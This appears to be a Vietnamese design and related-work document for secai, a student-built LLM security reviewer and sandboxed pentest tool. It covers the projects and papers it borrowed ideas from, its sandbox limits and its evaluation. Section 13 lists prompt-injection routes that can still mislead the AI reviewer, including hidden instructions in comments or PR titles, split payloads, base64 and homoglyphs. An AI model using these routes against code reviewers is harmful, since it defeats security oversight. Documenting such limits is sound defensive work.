# Công trình liên quan và những gì đã áp dụng

Tài liệu này dùng cho chương "Công trình liên quan" của báo cáo. Các dự án bên dưới đã được **đọc mã nguồn**
(clone, chỉ đọc, không chạy) để rút ra ý tưởng. **Không có dòng code hay prompt nào được sao chép**: mọi prompt và
code trong `secai` do nhóm tự viết lại; ý tưởng được ghi công ở đây. Giấy phép được đọc trực tiếp từ file LICENSE
của từng repo (ngày commit đã xem: 2026-10).

## 1. Dự án tham khảo

| Dự án | Giấy phép | Điều học được | Áp dụng trong secai |
|---|---|---|---|
| [anthropics/claude-code-security-review](https://github.com/anthropics/claude-code-security-review) | MIT, © 2025 Anthropic | Pipeline hai bước: tìm lỗi rồi một lượt riêng để loại false positive, có độ tin cậy và lý do; chỉ báo lỗi do PR mới thêm vào | `--second-pass` / tùy chọn "Second sceptical pass" ([code_scan.py](../secai/code_scan.py)); prompt tự viết |
| [mrwadams/stride-gpt](https://github.com/mrwadams/stride-gpt) | MIT, © 2024 Matt Adams | Kiểm tra bằng chứng bằng code (không tốn token) rằng đoạn mã AI trích dẫn có thật; DFD, điểm rủi ro, tách module | [evidence.py](../secai/evidence.py); DFD Mermaid + điểm rủi ro trong [report.py](../secai/report.py) |
| [awslabs/threat-designer](https://github.com/awslabs/threat-designer) | Apache-2.0, © Amazon | Schema threat có kiểu (asset, data flow, trust boundary), cú pháp mô tả threat, phân tích thiếu sót (gap) | Thêm `DataFlow`, `trust_boundaries`, cú pháp threat trong prompt; ma trận bao phủ STRIDE xác định (không dùng LLM) |
| [iris-sast/iris](https://github.com/iris-sast/iris) | MIT, © 2024 Ziyang Li, Saikat Dutta | LLM lọc kết quả của công cụ phân tích tĩnh; gợi ý riêng theo từng CWE trong prompt lọc; cặp mã lỗi/đã vá trong benchmark | [cwe_hints.yaml](../policies/cwe_hints.yaml) (28 gợi ý tự viết); cặp `vuln_shop`/`vuln_shop_fixed` đã có từ trước |
| [protectai/vulnhuntr](https://github.com/protectai/vulnhuntr) | **AGPL-3.0** | Lấy thêm ngữ cảnh theo từng vòng cho repo lớn | **Chỉ ý tưởng, không dùng code/prompt** do copyleft. Chưa triển khai (xem mục 4) |
| [OWASP ASVS](https://github.com/OWASP/ASVS) | **CC BY-SA 4.0** | Yêu cầu bảo mật dạng máy đọc được (CSV/JSON) | Chính sách trong `catalog.yaml` vẫn chỉ *tham chiếu mã* ASVS 4.0.3 (không có bản ánh xạ chính thức 4.0.3→5.0 cho ~104 mục để làm lại tự động); **ASVS 5.0 đầy đủ đã có riêng** ở `policies/asvs_5.0.yaml` (345 yêu cầu, import bằng `scripts/import_asvs.py`, preset riêng) — không phải thiếu hoàn toàn như dòng này từng ngụ ý |
| [BaaRai/ARTEX](https://github.com/BaaRai/ARTEX) (tiếp nối cộng đồng của Autumn-27; bản gốc không còn công khai) | **AGPL-3.0** | Dual-graph: asset graph ("cái gì tồn tại") + exploration graph ("đã thử gì") nối bằng anchor; fact/artifact một bước tạo ra vẫn neo lại, dùng được ở bước sau thay vì khoá chết trong bước đó | `OracleResult.artifact` + `ScanFinding.chained_from` ([secai/oracles.py](../secai/oracles.py), [secai/models.py](../secai/models.py)) — xem mục 24 bên dưới và [THIRD_PARTY_NOTICES.md](../THIRD_PARTY_NOTICES.md); **công cụ pentest tấn công thật, là offensive-security tool theo đúng README của nó** — chỉ đọc kiến trúc, không chạy, không chép code |

Không xem xét kỹ: OWASP Threat Dragon (chưa clone, không kiểm tra giấy phép), OWASP Benchmark (chưa kiểm tra
giấy phép; chỉ mượn cách chấm điểm). Công cụ pentest tự động nhắm vào hệ thống đang chạy nằm ngoài phạm vi đồ án.

> Vòng nghiên cứu thứ hai (theo từng module, kèm đích đánh giá bên ngoài): xem [open_source_map.md](open_source_map.md).

## 2. Điểm khác biệt của secai
- Test bảo mật do AI sinh **được thực thi thật** trong sandbox Docker không mạng, khẳng định hành vi *an toàn*
  (fail = có lỗi), và được **kiểm tra tính hợp lệ** bằng cách chạy lại trên bản đã vá. STRIDE GPT chỉ sinh test dạng
  văn bản (Gherkin) và không chạy.
- Chính sách là **thư viện chọn được** (preset / bộ lọc / AI đề xuất / AI sinh có duyệt), và chọn chính sách quyết
  định finding nào được sinh test.
- Đánh giá có **ground truth, mẫu code an toàn (decoy) và chỉ số Youden**, trong khi claude-code-security-review chỉ có
  harness chạy thử trên một PR, không có điểm chuẩn.

## 3. Tài liệu học thuật (đã đối chiếu trang arXiv)
- Z. Li, S. Dutta, M. Naik. *IRIS: LLM-Assisted Static Analysis for Detecting Security Vulnerabilities*. arXiv:2405.17238
  (v3, 2025). CodeQL phát hiện 27/120 lỗ hổng của CWE-Bench-Java, IRIS + GPT-4 phát hiện 55. *Trang arXiv không nêu
  hội nghị; hãy kiểm tra nơi công bố chính thức trước khi trích dẫn.*
- Y. Ding et al. *Vulnerability Detection with Code Language Models: How Far Are We?* (PrimeVul). ICSE 2025,
  arXiv:2403.18624. Mô hình 7B giảm từ 68.26% F1 (BigVul) xuống 3.09% (PrimeVul); đề xuất đánh giá theo **cặp mã lỗi/đã vá**.
- G. P. Bhandari, A. Naseer, L. Moonen. *CVEfixes: Automated Collection of Vulnerabilities and Their Fixes from
  Open-Source Software*. PROMISE 2021, arXiv:2107.08760. 5,365 CVE, 5,495 commit sửa lỗi.

**Đã xác minh thêm, 2026-11-18 (xem §21):**
- B. et al. *ZeroFalse: Improving Precision in Static Analysis with LLMs*. arXiv:2510.02534 (10/2025), giấy phép bài
  báo CC BY 4.0, không có mã nguồn công khai tìm được. F1 0,912 trên OWASP Java Benchmark bằng LLM phán quyết lại
  kết quả SAST đã làm giàu bằng trace luồng dữ liệu và ngữ cảnh riêng theo CWE - gần như cùng kiến trúc với secai
  (SAST + LLM lọc) nhưng trên Java và điểm cao hơn hẳn.
- *LLM4FPM: Utilizing Precise and Complete Code Context to Guide LLM in Automatic False Positive Mitigation*.
  arXiv:2411.03079v2. Loại được >85% báo nhầm trên 8 dự án mã nguồn mở bằng cách trích ngữ cảnh mã đầy đủ hơn trước
  khi hỏi LLM.

**Đã xác minh thêm, 2026-11-20 (xem §22):**
- Tencent + Fudan. *Reducing False Positives in Static Bug Detection with LLMs: An Empirical Study in Industry*.
  ICSE 2026 SEIP, arXiv:2601.18844 (trước đó ghi "chưa xác minh" - nay đã đối chiếu). Majority-vote 3 lượt (chống
  nhiễu ngẫu nhiên của LLM) là MỘT thành phần trong tổ hợp kỹ thuật đạt loại 94-98% báo nhầm, recall 0,86-0,88, trên
  hệ thống quảng cáo thật của Tencent - không tách riêng được đóng góp của riêng vote.
- M. A. Ullah, A. Serwadda. *Vibe Coding on Trial: Operating Characteristics of Unanimous LLM Juries*. arXiv:2602.18492
  (02/2026). Lập luận **đồng thuận tuyệt đối (unanimity) hợp lý hơn đa số (majority)** khi chi phí sai (chấp nhận
  nhầm cái sai) cao hơn chi phí từ chối nhầm cái đúng (rơi về người duyệt) - đúng tình huống secai đang đo (báo
  nhầm PR sạch tốn hơn bỏ sót, theo RQ2 quy mô 222).

**Chưa xác minh** (agent nghiên cứu nhắc tới nhưng mình chưa đối chiếu nguồn; kiểm tra trước khi dùng): CVE-Genie
(arXiv:2509.01835), các con số trong OWASP Benchmark và Juliet/SARD.

## 4. Chưa làm (hướng cho đồ án tốt nghiệp)
- **Lấy ngữ cảnh theo vòng** cho file/repo lớn (hiện file > 60k ký tự bị bỏ qua và ghi vào báo cáo).
- **Tập dữ liệu ngoài — một phần đã làm.** "10 lỗi trên một ứng dụng là điểm yếu lớn nhất khi bảo vệ" vẫn
  đúng cho module 2/3/5, nhưng module 4 giờ có baseline SAST-only thật trên **OWASP Benchmark for Python**
  (220 file, 14 CWE — xem README "Kết quả hiện có"): P 0.62, R 0.26, F1 0.36, Youden 0.10. Hạ tầng
  (`scripts/fetch_targets.sh`, `eval/make_benchmark_truth.py`, `eval/ground_truth_benchmarkpython.yaml`) đã
  có sẵn từ commit đầu nhưng chưa từng chạy thật cho tới lần này; chạy nó mới lộ ra một bug thật đáng kể của
  chính secai (semgrep bị `.gitignore` của repo bao ngoài âm thầm chặn hoàn toàn trên các thư mục như
  `data/`/`targets/` — đã vá, xem commit "Fix semgrep silently scanning zero files..."). **Còn thiếu:** chạy
  lại với LLM bật (SAST+LLM trên benchmark) khi có API key, và cặp mã lỗi/đã vá Python từ CVEfixes cho
  module 2/3/5 như đề xuất ban đầu.
- Ánh xạ chính sách sang yêu cầu **ASVS 5.0** (cần tôn trọng ShareAlike nếu chép lời văn của ASVS).
- Cache theo hash(nội dung file + bộ chính sách + phiên bản prompt) để giảm chi phí; pass phân tích thiếu sót (gap) bằng LLM.

## 6. Kiểm thử HTTP thật trong mạng cô lập (module 5, chế độ `http`)

Ngoài chế độ `inprocess` (Flask test client), module 5 có thêm chế độ `http`: ứng dụng của người dùng được
build thành image riêng (`secai/http_target.py`) và chạy trên mạng Docker `--internal` — không có gateway, không
có đường ra internet, không publish port ra máy host. Test do AI sinh gửi HTTP thật qua một client Python bị
giới hạn cứng số request và ghi log từng request (`secai/_http_client.py`); import `requests`/`socket`/
`urllib.request` trực tiếp trong code AI sinh bị cấm ở bước kiểm tra AST, nên không có đường nào để tự mở kết nối
ngoài client đó.

Test ở chế độ `http` chỉ được sinh ra để xác nhận lỗi mà module 4 (code review) đã tìm thấy — không có bước tự
do khám phá, không tự tra cứu exploit/CVE, không gọi công cụ tấn công ngoài.

Đã kiểm chứng bằng Docker thật (`tests/test_http_mode.py`): 2 test tham chiếu (SQL injection, IDOR) xác nhận đúng
trên `vuln_shop`, cả 2 pass trên `vuln_shop_fixed`, mẫu an toàn không bị báo nhầm; log request được nhúng vào báo
cáo để tái hiện.

## 8. Scenario engine (mini-DSL): mở rộng probe một bước thành nhiều bước

Vẫn giữ nguyên nguyên tắc "probe là dữ liệu, secai tự thực thi, AI không viết code": `Scenario`
(`secai/models.py`) là danh sách `Step` theo đúng 4 thao tác `send`/`extract`/`assert`/`repeat`, được diễn
giải bởi một trình thông dịch Python xác định (`secai/_scenario_runner.py`) — không có nhánh
`eval`/`exec`/import động nào trong toàn bộ module.

**Khoảng trống được lấp:** Probe một bước không thể kiểm thử lỗi cần giá trị động (ID vừa tạo, token CSRF từ
response trước) hay chuỗi lặp có giới hạn mà không liệt kê thủ công từng request (như brute-force trước đây phải
liệt kê N probe riêng). Scenario giải quyết cả hai bằng 4 thao tác tối giản: `extract` đọc giá trị từ response
thật (status/header/json_path/regex/text_contains), `assert` so sánh (gồm so hai bước với nhau, gộp luôn vai trò
"compare" thay vì thêm một động từ riêng), `repeat` lặp có giới hạn cứng (`MAX_REPEAT=15`, tổng bước
`MAX_STEPS=16`).

**Kiểm chứng:** 27 test đơn vị (không cần Docker, dùng client giả) cho từng loại extractor/assert/repeat/giới hạn
ngân sách; 2 test Docker thật trên `vuln_shop`: chứng minh IDOR bằng cách trích owner id thật từ response
`/orders/1` (của alice) rồi so với owner id thật của `/orders/2` (của bob) — một việc Probe một bước không biểu
diễn được; và xác nhận cơ chế chống bịa bằng chứng hoạt động đúng với cả evidence đến từ scenario (id bước không
có thật bị loại khỏi finding, giống hệt cơ chế đã có cho probe).

**Vulnerability chain (PoC xuyên nhiều route, không chỉ một lỗ hổng đơn lẻ):** `Scenario.steps` không bị ràng
buộc vào một route — mỗi `send` step có `path` riêng, nên một scenario có thể dùng giá trị rò rỉ ở route A
(IDOR tại `/orders/<id>`) để thực hiện hành động có đặc quyền ở route B (`/admin/users/<id>/delete`), chứng
minh **impact đầy đủ** thay vì chỉ sự tồn tại của từng lỗ hổng riêng lẻ. `SCENARIO_PLAN_SYSTEM` yêu cầu rõ:
khi một giá trị rò rỉ ở một entry point cho phép kiểm thử impact ở entry point khác, phải chain chúng trong
cùng một scenario; `JUDGE_SYSTEM` yêu cầu `reproduction` thuật lại toàn bộ chain theo thứ tự khi các bước
`send` chạm nhiều path khác nhau. `ScenarioStepResult` ghi lại `method`/`path` **thật** (đã thay thế biến) của
mỗi lần gửi, để cả judge lẫn báo cáo đều thấy chính xác request nào đã thật sự được gửi ở từng bước — không chỉ
suy luận từ lời tường thuật. Kiểm chứng bằng test Docker thật: alice đọc được `user_id` của bob qua IDOR ở
`/orders/2`, giá trị đó được dùng để xóa tài khoản của bob qua `/admin/users/2/delete` (không cần đăng nhập) —
thành công trên `vuln_shop`, bị chặn trên `vuln_shop_fixed` (ownership check làm bước 1 thất bại, khiến giá trị
rò rỉ không tồn tại để dùng ở bước 2). Vẫn không có dòng code AI nào được thực thi — toàn bộ chain vẫn chỉ là
`send`/`extract`/`assert` do `_scenario_runner.py` diễn giải.

## 8b. Coverage ledger: "negative space" của báo cáo

Mỗi finding của module 5b giờ đi kèm một *coverage ledger*: với mỗi (entry_point, risk_area) thực sự đã xét
trong bằng chứng thật, ghi lại outcome (`no_issue_found`/`ruled_out`/`not_applicable`/`needs_follow_up`) kèm
bằng chứng bắt buộc nếu outcome khác "đã báo cáo". Đây là mô hình **dữ liệu báo cáo thuần túy**, không liên
quan thực thi code — mục đích là trả lời không chỉ "tìm thấy gì" mà cả "đã xét những gì và vì sao không thành
finding", phần "negative space" mà một báo cáo client cần để đáng tin.

secai áp dụng (schema/wording tự viết): thêm `CoverageEntry` (`entry_point`, `risk_area`,
`outcome` ∈ `no_issue_found/ruled_out/not_applicable/needs_follow_up`, `evidence`) và field `coverage:
list[CoverageEntry]` vào `ScanReport` (`secai/models.py`), bổ sung thêm bên cạnh `secure_entry_points`/
`not_probed` cũ (không phá tương thích ngược). `JUDGE_SYSTEM` yêu cầu LLM điền một dòng coverage cho mỗi
(entry_point, risk area) thực sự đã xét trong bằng chứng thật, nêu rõ kiểm soát nào đã loại trừ rủi ro hoặc vì
sao chưa kết luận được — thay vì chỉ nói "an toàn" một cách chung chung. `scan_markdown` render thêm bảng
"Coverage - what was checked and how it closed". Đây chính là phần giải quyết trực tiếp yêu cầu "kiểm thử sâu
và chi tiết": báo cáo giờ nêu rõ *đã kiểm tra risk gì, loại trừ bằng cơ chế nào*, không chỉ liệt kê entry point
"an toàn".

## 10. Đẩy mạnh lõi 5b: mở rộng số lượng và kiến thức kỹ thuật

Yêu cầu làm cho **chính module pentest của đồ án** (5b) mạnh gần bằng một agent pentest chuyên biệt. Thực
hiện đúng khuôn kiến trúc đã có — nới số lượng và phạm vi kiến thức, không nới ranh giới thực thi:

- **Giới hạn cứng được nâng đáng kể**, vẫn là số hữu hạn ghi rõ trong source (không có chế độ "không giới
  hạn"): `DEFAULT_MAX_PROBES_PER_ENTRY` 3→5, `DEFAULT_MAX_TOTAL_PROBES` 60→120, `DEFAULT_MAX_REQUESTS` 400→800,
  `DEFAULT_MAX_SCENARIOS` 5→8 (`secai/dynamic_scan.py`); `MAX_STEPS` 12→16, `MAX_REPEAT` 10→15
  (`secai/_scenario_runner.py`); `--rounds` mặc định 2→3, trần tối đa 5→8 (`secai/cli.py`). Mỗi lần nâng vẫn
  đi kèm test khóa giá trị (`tests/test_dynamic_scan.py::test_scan_bounds_are_still_hard_caps_but_raised_for_thoroughness`)
  để một thay đổi vô tình sau này không âm thầm nới hay siết lại các con số đã được cân nhắc.
- **Mở rộng `policies/scan_categories.yaml` từ 6 lên 12 nhóm kỹ thuật** (vẫn chỉ là văn bản hint nối vào
  `PLAN_SYSTEM`, viết dựa trên OWASP Testing Guide công khai): thêm `ssrf` (chỉ trỏ vào
  địa chỉ trong mạng sandbox cô lập, không bao giờ ra ngoài), `security_misconfig` (header bảo mật thiếu,
  banner debug, path cấu hình bị lộ), `csrf_clickjacking`, `open_redirect`, `insecure_deserialization_xxe`
  (chỉ kiểm tra bằng entity/payload vô hại, không khai thác XXE thật để đọc file), `info_disclosure` (lộ
  stack trace, id-enumeration qua khác biệt 403/404, field JSON thừa so với UI).
- Không có field hay cơ chế thực thi mới: mọi kỹ thuật trên vẫn nằm gọn trong `Probe`/`Scenario` sẵn có
  (method/path/header/body, `send`/`extract`/`assert`/`repeat`); "mạnh hơn" đến từ số lượng được phép dò sâu
  hơn và kiến thức tấn công rộng hơn trong prompt lập kế hoạch, không phải từ việc nới ranh giới thực thi.

## 11. Vòng nghiên cứu thứ ba: reviewer bảo mật dựa trên agent (Cloudflare, OpenAI, Anthropic)

Nguồn đã đọc (ngày xem: 2026-10-26). Hai nguồn đầu đọc trực tiếp; **OpenAI Codex Security chỉ qua các bài tóm tắt**
(trang chính trả HTTP 403), nên chi tiết kiến trúc và mọi con số của nó là *thứ cấp, chưa xác minh*.

| Dự án | Điều học được | Áp dụng trong secai |
|---|---|---|
| [cloudflare/security-audit-skill](https://github.com/cloudflare/security-audit-skill) (MIT) | 6 pha: trinh sát → săn lỗi theo **coverage ledger** → **verifier mới (ngữ cảnh sạch) cố bác bỏ từng ứng viên** → xuất bản ghi theo schema → xác minh độc lập → báo cáo chỉ sinh từ bản ghi đã xác minh. Ba kết luận tách bạch: `confirmed` / `needs_validation` / `rejected`. Lỗi đã bị lớp phòng thủ khác chặn chỉ là "hardening note" | [verify.py](../secai/verify.py): một lượt gọi riêng cho mỗi finding, kết luận `confirmed`/`needs_validation`/`rejected`, `--verify`; báo cáo hiển thị rõ "chưa chứng minh" khác "đã bác bỏ" |
| [Cloudflare AI code review](https://blog.cloudflare.com/ai-code-review/) | Tối đa 7 reviewer chuyên biệt + coordinator gộp trùng/lọc suy đoán; **phần "đừng báo cái gì" quan trọng hơn phần "báo cái gì"**; phân tầng theo rủi ro (trivial/lite/full, đường dẫn nhạy cảm luôn full); **xóa thẻ ranh giới prompt khỏi nội dung người dùng**; circuit breaker + failback theo loại lỗi; retry khi đầu ra bị cắt | `NOISE_RULES` ([llm.py](../secai/llm.py)) dùng chung cho triage/PR/design/verifier; `wrap_artifact` vô hiệu hóa thẻ `</artifact>` giả; `--tiered` cho PR review ([pr_review.py](../secai/pr_review.py)); retry theo loại lỗi và thử lại khi đầu ra bị cắt trong agent loop |
| [OpenAI Codex Security](https://openai.com/index/introducing-aardvark/) (trước là Aardvark; *thứ cấp*) | Threat model của dự án dẫn đường cho việc soi code; **xác nhận lỗi trong sandbox trước khi báo cáo**; sau đó mới đề xuất và kiểm tra bản vá | `review --threat-model`: mỗi file được kiểm tra với từng threat của module 3, báo cáo "Threat coverage" ([code_scan.py](../secai/code_scan.py)); `finding_outcomes`: kết quả module 5 gắn ngược vào từng finding (đã tái hiện / không tái hiện / test không đáng tin) |
| [Anthropic claude-code-security-review](https://www.anthropic.com/news/automate-security-reviews-with-claude-code) | Quét theo diff, lọc false positive; README tự nhận **chưa chống được prompt injection**, chỉ nên dùng cho PR tin cậy | Đã có từ vòng 1 (mục 1); điểm hạn chế trên giờ được xử lý một phần bằng việc vô hiệu hóa thẻ ranh giới |

Nhận xét tự đánh giá (đối chiếu mã nguồn trước khi sửa): module 1–4 là *một lượt gọi LLM cho mỗi file/tài liệu*,
không có bước phản biện độc lập, không nối threat model với code review, `wrap_artifact` không lọc thẻ đóng, và
prompt chỉ liệt kê điều cần báo. Đó là các khoảng trống mà mục này lấp.

**Đã làm sau đó (cùng ngày):** reviewer chuyên biệt cho *code review* (`review --hunt`, dùng hướng dẫn MIT của Cloudflare),
luật secret Gitleaks, bộ loại trừ nhiễu của Anthropic, ASVS 5.0, báo cáo khoảng trống catalog pytm, PR lớn chia lô —
xem [THIRD_PARTY_NOTICES.md](../THIRD_PARTY_NOTICES.md).

**Chưa làm:** coordinator bằng LLM (hiện gộp xác định); tự động sinh và kiểm tra bản vá (Codex Security có bước này); circuit breaker/failback giữa các model;
loại trừ nhiễu cho PR review (mới áp dụng cho code review). **Chưa đo:** chưa có
số liệu so sánh trước/sau trên benchmark với LLM thật (hạn mức API) — mọi cải tiến trên mới được kiểm tra bằng test
offline với LLM giả lập, nên chưa thể khẳng định chúng tăng độ chính xác bao nhiêu.

**Cập nhật (vòng 4):** coverage ledger cho code review đã làm ([ledger.py](../secai/ledger.py), chuyển mã từ Cloudflare); trạng thái finding
qua các lần push ([pr_state.py](../secai/pr_state.py), dẫn xuất từ PR-Agent); `confirmed` phải có trace hợp lệ
([trace_check.py](../secai/trace_check.py), chuyển mã từ Cloudflare). Chi tiết: THIRD_PARTY_NOTICES.md.

## 12. Vòng nghiên cứu cho module 3 (threat model), 2026-10-31

Đọc từ nguồn gốc, không dùng bài tổng hợp; giấy phép lấy từ tệp LICENSE đã tải về (xem THIRD_PARTY_NOTICES.md).

**Tài liệu học thuật.** Chỉ tìm được **một** benchmark chấm threat model do LLM sinh ra cho cả thiết kế:
Munshi và cs. (Amazon), *ACSE-Eval*, arXiv:2505.11565 (100 kịch bản AWS, 115 threat, hai kỹ sư bảo mật viết đáp án;
độ phủ khung STRIDE/ATT&CK/OWASP, ROUGE-L, cosine embedding, độ phủ CWE; trung bình ± SE trên 3 lần chạy, nhiệt độ 0; STRIDE tốt nhất 98,7%,
ATT&CK 49,9%, CWE 39,1%; **không** báo cáo precision hay F1). Bộ dữ liệu công khai trên Hugging Face, giấy phép dữ liệu không nêu trong bài
(mã đánh giá MIT) nên **không tải về**. Mbaka và Tuma, ESEM 2024 (arXiv:2408.07537), thí nghiệm 2×2: LLM giúp tìm nhiều threat thật hơn nhưng
cũng thêm nhiều dương tính giả (khoảng 7,4 so với 3,1 trên mỗi người, bản chạy thử 41 sinh viên); sơ đồ luồng dữ liệu không cải thiện có ý nghĩa.
Các bài phân loại STRIDE cho 5G (arXiv:2505.04101, 2605.10808) báo độ chính xác tối đa 72% và hiện tượng bịa. **Không tìm thấy** bài nào đo ablation
của nhiều lượt, truy xuất catalog, DFD trước hay tự phản biện cho việc sinh threat (chưa kiểm chứng là không tồn tại): ablation của đồ án là mới, không trùng.
**Không tìm thấy** định nghĩa citable cho độ chất lượng không nhãn; các chỉ số của secai (truy vết bằng chứng, trùng lặp, ô STRIDE còn trống,
id tồn tại) là định nghĩa của nhóm.

**Dự án mã nguồn mở đã đọc:** awslabs/threat-composer (Apache-2.0; schema và thiết kế đánh giá), RedHat agentic-threat-modeling (Apache-2.0),
threat-model-cookbook (CC BY 4.0), argus-tm, hai repo MIT nhỏ (llm-threat-modeling-agents, llm-threat-modeling), threatspec (MIT, đã ngừng).
Bẫy giấy phép: kho OWASP LLM Top 10 là **CC BY-SA 4.0**, kho OWASP AI Security and Privacy Guide **không có LICENSE**, repo CSA MAESTRO chỉ có dòng "MIT" trong README
và không phải bản thân khung MAESTRO: cả ba chỉ trích dẫn id, không chép.

**Quyết định (đã làm):** (1) bảng STRIDE theo loại phần tử của Microsoft SDL 2006, viết lại 4 dòng + trích dẫn; (2) năm luật cấu trúc theo id và CWE của Threagile (MIT),
**viết lại** theo schema của secai, không chép mã; (3) bảng id CWE/CAPEC (điều khoản MITRE: giữ bản quyền và giấy phép) và ATLAS (Apache-2.0) trích từ dữ liệu gốc
để kiểm id trong `references` offline: kiểm tra này loại được id bịa, **không** chứng minh id đúng ngữ cảnh; (4) bằng chứng threat phải là câu nguyên văn,
kiểm bằng code như bước design review; (5) công cụ chấm `eval/evaluate_design.py` nhận nhiều lần chạy và in độ chồng lấn giữa các lần.
**Không làm:** xuất thêm định dạng threat-composer (đã có Threat Dragon), tải ACSE-Eval, nhúng văn bản OWASP LLM Top 10.
Còn mở: ánh xạ STRIDE-CAPEC không có nguồn chính thức (XML của CAPEC không có từ "STRIDE"), nên không khẳng định có.

## 13. Vòng nghiên cứu cho module 4 (review code và PR), 2026-11-02

Ba hướng nghiên cứu độc lập, mỗi hướng đọc mã nguồn thật trong bản clone (không chạy mã), rồi tôi tự kiểm lại các điểm quyết định trong clone trước khi dùng.
Số đo F1 của các bài báo chỉ đọc ở mức tóm tắt, trên model mạnh và bài toán lọc cảnh báo của bộ quét tĩnh, nên **chưa dùng làm bằng chứng** cho hệ thống này.

| Hướng | Dự án (giấy phép) | Lấy gì | Không lấy gì và vì sao |
|---|---|---|---|
| Đầu vào PR | reviewdog (MIT) | `unquoteCStyle` chuyển sang Python (`secai/pr_review.py`); ý tưởng bản đồ (đường dẫn mới, dòng mới) để biết dòng nào neo được | phần Go còn lại |
| | unidiff (MIT) | dùng làm dependency để đọc diff theo số dòng của header `@@` | whatthepatch: yếu hơn (`splitlines`, không có tách đường dẫn quote) |
| | PR-Agent (MIT) | cách tách dòng chỉ theo `\n`; thông báo file bị bỏ trong prompt | gói theo ngân sách token |
| | claude-code-security-review (MIT) | chỉ làm ví dụ ngược: chỉ lấy tối đa 100 file, loại cả file nếu chứa `@generated` (kẻ tấn công lợi dụng được) | |
| Kiểm chứng, giảm báo nhầm | claude-code-security-review (MIT) | 8 tiền lệ đưa vào bước xác minh (`PRECEDENTS` trong `secai/llm.py`) | tiền lệ "không cần rate limiting" (mâu thuẫn POL-12), "secrets trên đĩa", "audit log"; và cách xử lý lỗi **fail-open** (giữ finding với điểm 10.0) |
| | PR-Agent (MIT) | ý tưởng chấm lại từng đề xuất ở lượt thứ hai | điểm số 0–10: chưa có số đo nào cho thấy nó có ích; vết nguồn→đích kiểm bằng code chặt hơn |
| | IRIS (MIT) | ý tưởng gợi ý theo CWE và phải nêu nguồn, đích; thành danh sách kiểm tra phân quyền trong prompt PR (`AUTHZ_CHECK`, tự viết) | |
| | vulnhuntr (AGPL-3.0) | chỉ ý tưởng (xin thêm ngữ cảnh khi cần) | không chép mã hay prompt |
| Bảo vệ reviewer | ruff, rustc (MIT) | danh sách ký tự bidi và ký tự ẩn (`secai/hidden_chars.py`) | |
| | PR-Agent (MIT) | kiểm tra tác giả comment trạng thái; một marker duy nhất; thoát `-->`; chỉ giải quyết khi head SHA đổi | đọc cấu hình từ nhánh mặc định: chưa cần vì secai nhận cấu hình từ dòng lệnh |

**Phát hiện nhờ nghiên cứu:** luật loại trừ "dịch vụ không cần rate limiting" mà `secai/exclusions.py` lấy từ Anthropic mâu thuẫn với POL-12 ("Login must be rate limited"),
và có thể góp phần vào việc sót CWE-307; đã sửa. Phần gợi ý theo CWE chỉ được đưa vào prompt khi bộ quét tĩnh đã tìm ra finding thuộc CWE đó, nên với lỗi **thiếu kiểm tra**
(CWE-307, 639, 862) model không được nhắc đi tìm; đã thêm danh sách kiểm tra vào prompt PR.

**Chưa kiểm chứng bằng số đo:** tác động của tiền lệ trong bước xác minh lên tỷ lệ báo nhầm trên PR sạch, và của danh sách kiểm tra phân quyền lên recall CWE-307/639/862.

**Những tấn công mà không biện pháp nào ở trên chặn được (hạn chế phải ghi vào luận văn):** chỉ thị bằng chữ thường trong comment, docstring, tên file, tiêu đề PR mà model làm theo;
tách payload qua nhiều file hoặc nhiều lần push; mã độc viết sao cho model cho là lành; payload mã hóa (base64); ký tự giống nhau (homoglyph); file bị bỏ vì quá lớn;
token của bot bị lộ hoặc maintainer sửa comment của bot; PR từ fork làm lộ secrets nếu workflow cấu hình sai.

## 14. Vòng nghiên cứu cho module 2 và chế độ agent (2026-11-02)

Ba hướng độc lập, mỗi hướng đọc mã nguồn hoặc bài báo thật; các điểm quyết định tôi tự kiểm lại trong bản clone trước khi dùng. Câu hỏi xuất phát từ số đo:
module 2 không có pass nhầm hay bỏ nhầm trên 192 ô nhưng 85% ô ở `needs_review`, và chế độ `--agent` thực chất chỉ điều phối các lượt chấm cố định.

**1. Ai quyết định "không áp dụng", dựa trên gì** (đã đọc: OpenSCAP/XCCDF, OSCAL, NIST SP 800-53 r5, ASVS 5.0, Checkov, InSpec, Threagile, pytm; Kubescape, Kyverno, Gatekeeper, Prowler chỉ lướt qua)

| Nguồn (giấy phép) | Cơ chế | Điều rút ra |
|---|---|---|
| XCCDF/OpenSCAP (LGPL-2.1) | `notapplicable` do **engine** quyết định từ bộ chọn `<platform>` (CPE) khai báo trên luật; tách riêng `notchecked`, `notselected` | tách "không áp dụng" khỏi "chưa kiểm được"; chỉ lấy ý tưởng, không chép mã (LGPL) |
| OSCAL (CC0), NIST 800-53 r5, ASVS 5.0 | `not-applicable` kèm lý do; NIST: "lý do cho mọi quyết định cắt giảm"; ASVS: phải ghi trong báo cáo | **con người** quyết định và ghi lý do |
| Checkov, Threagile, pytm (Apache-2.0, MIT) | bộ chọn/điều kiện do tác giả luật viết, **code đánh giá trên mô hình có cấu trúc**; pytm dùng điều kiện qua AST có danh sách cho phép | mô hình của secai: bộ chọn là `requires_any` và `system_types` |
| InSpec (Apache-2.0) | `only_if` kèm thông điệp; waiver tách riêng, bắt buộc `justification` | điều kiện cộng lý do, và kênh miễn trừ do người sở hữu |
| AWS Security Agent (tài liệu công khai, độc quyền) | trường "Applicability" văn xuôi trên từng yêu cầu, **cùng LLM** đọc design và quyết cả áp dụng lẫn tuân thủ; tài liệu không nêu yêu cầu bằng chứng | đây chính là cơ chế ban đầu của secai (`not_applicable_when`) và là điểm yếu đã đo |

Kết luận của báo cáo: trong các nguồn đã đọc, **không công cụ nào để thành phần chấm tuân thủ tự do quyết định không áp dụng**; AWS là ngoại lệ duy nhất. Chưa tìm kiếm trên GitHub các công cụ mã nguồn mở kiểm tài liệu bằng LLM.

**2. Kiểm tài liệu bằng LLM mà không bỏ cuộc ở mọi thứ** (đọc bài báo; số trong bảng là của các tác giả, đo trong điều kiện khác ta)

| Mẫu hình | Bằng chứng đo được | Đánh giá cho secai |
|---|---|---|
| Trích xuất sự kiện rồi quy tắc xác định (PolicyGuard, arXiv 2606.32004, đã đọc bản đầy đủ) | độ chính xác 93,4 so với 73–76; F1 vi phạm 73,7 so với khoảng 42; **một** lĩnh vực (NDA), dữ liệu riêng, mã không công bố, không đo tỷ lệ bỏ cuộc hay kết luận sai | xác nhận cấu trúc, **không** xác nhận độ an toàn của ta |
